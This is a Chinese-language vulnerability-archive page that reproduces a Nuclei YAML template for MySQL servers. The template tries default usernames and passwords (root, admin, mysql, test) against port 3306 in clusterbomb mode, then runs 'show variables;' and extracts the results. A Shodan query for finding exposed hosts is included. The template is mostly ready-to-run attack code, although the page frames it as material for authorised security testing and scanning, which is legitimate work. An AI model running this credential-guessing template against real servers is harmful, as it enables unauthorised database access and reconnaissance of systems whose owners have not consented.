---
title: 'mysql-show-variables: MySQL - Show Variables'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: mysql
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/mysql/mysql-show-variables.yaml
biupoc_url: https://poc.biu.life/ti/oFt8YZe0KOU58U8_4gZXK8xgdz73bYAm0CM3FyDdnlAPyT0IIxcBZWraKDbJuSmtTKmlVJoVuCc_xdbA
references:
- https://dev.mysql.com/doc/en/show-variables.html
- https://www.geeksforgeeks.org/mysql/mysql-show-variables-statement/
- https://oneuptime.com/blog/post/2026-03-31-mysql-show-variables/view
- https://www.tutorialspoint.com/mysql/mysql_show_variables_statement.htm
- https://dev.mysql.com/doc/en/server-system-variables.html
- https://blogs.oracle.com/mysql/exploring-the-mysql-server-system-variables-and-set-statements
- https://mariadb.com/docs/server/reference/sql-statements/administrative-sql-statements/show/show-variables
- https://dev.mysql.com/doc/refman/9.1/en/using-system-variables.html
- https://stackoverflow.com/questions/72074904/mysql-query-value-of-global-variable
---

# mysql-show-variables: MySQL - Show Variables

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oFt8YZe0KOU58U8_4gZXK8xgdz73bYAm0CM3FyDdnlAPyT0IIxcBZWraKDbJuSmtTKmlVJoVuCc_xdbA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：mysql
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Attempts to show all variables on a MySQL server.

## PoC

```yaml
id: mysql-show-variables

info:
  name: MySQL - Show Variables
  author: DhiyaneshDk
  severity: high
  description: Attempts to show all variables on a MySQL server.
  reference:
    - https://nmap.org/nsedoc/scripts/mysql-variables.html
  metadata:
    max-request: 16
    shodan-query: "port:3306"
  tags: js,mysql,network,enum,discovery

javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      let m = require('nuclei/mysql');
      let c = m.MySQLClient();
      let response = c.ExecuteQuery(Host,Port,User,Pass,Query);
      Export(response);

    args:
      Host: "{{Host}}"
      Port: "3306"
      User: "{{usernames}}"
      Pass: "{{passwords}}"
      Query: "show variables;"

    payloads:
      usernames:
        - root
        - admin
        - mysql
        - test
      passwords:
        - root
        - admin
        - mysql
        - test
    attack: clusterbomb

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - "success == true"

    extractors:
      - type: json
        part: response
        json:
          - '.Rows[].Variable_name'
# digest: 4a0a004730450220496bd94854e19e19e5014d1808dca110310c5c104bef45e916d3a9a4f5448a34022100bf67e6404b501990a261d01e34b35b5d76e96b00f4e6a9ed9b6e390967c7dbd2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mysql-show-variables-mysql-show-variables.yaml`](../../pocs/2025/2025_mysql-show-variables-mysql-show-variables.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/mysql/mysql-show-variables.yaml
- https://dev.mysql.com/doc/en/show-variables.html
- https://www.geeksforgeeks.org/mysql/mysql-show-variables-statement/
- https://oneuptime.com/blog/post/2026-03-31-mysql-show-variables/view
- https://www.tutorialspoint.com/mysql/mysql_show_variables_statement.htm
- https://dev.mysql.com/doc/en/server-system-variables.html
- https://blogs.oracle.com/mysql/exploring-the-mysql-server-system-variables-and-set-statements
- https://mariadb.com/docs/server/reference/sql-statements/administrative-sql-statements/show/show-variables
- https://dev.mysql.com/doc/refman/9.1/en/using-system-variables.html
- https://stackoverflow.com/questions/72074904/mysql-query-value-of-global-variable
